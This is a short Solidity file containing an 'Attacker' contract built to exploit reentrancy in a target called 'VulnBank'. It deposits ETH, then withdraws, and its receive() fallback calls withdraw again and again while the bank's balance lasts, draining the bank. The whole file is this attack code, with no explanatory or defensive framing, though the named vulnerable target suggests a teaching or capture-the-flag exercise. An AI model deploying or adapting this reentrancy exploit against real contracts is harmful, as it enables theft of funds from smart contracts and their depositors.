pragma solidity ^0.9.0;

interface VulnBank{
    function deposit() external payable;
    function withdraw(uint amount) external;
}

contract Attacker{
    VulnBank public bank;
    uint256 public val;

    constructor(address _target){
        bank=VulnBank(_target);
    }

    function attacker() external payable{
        require(msg.value>0, "need ETH");

        val=msg.value;
        bank.deposit{value: msg.value}();
        bank.withdraw(msg.value);
    }

    receive() external payable{
        if(address(bank).balance>=val){
            bank.withdraw(val);
        }
    }
}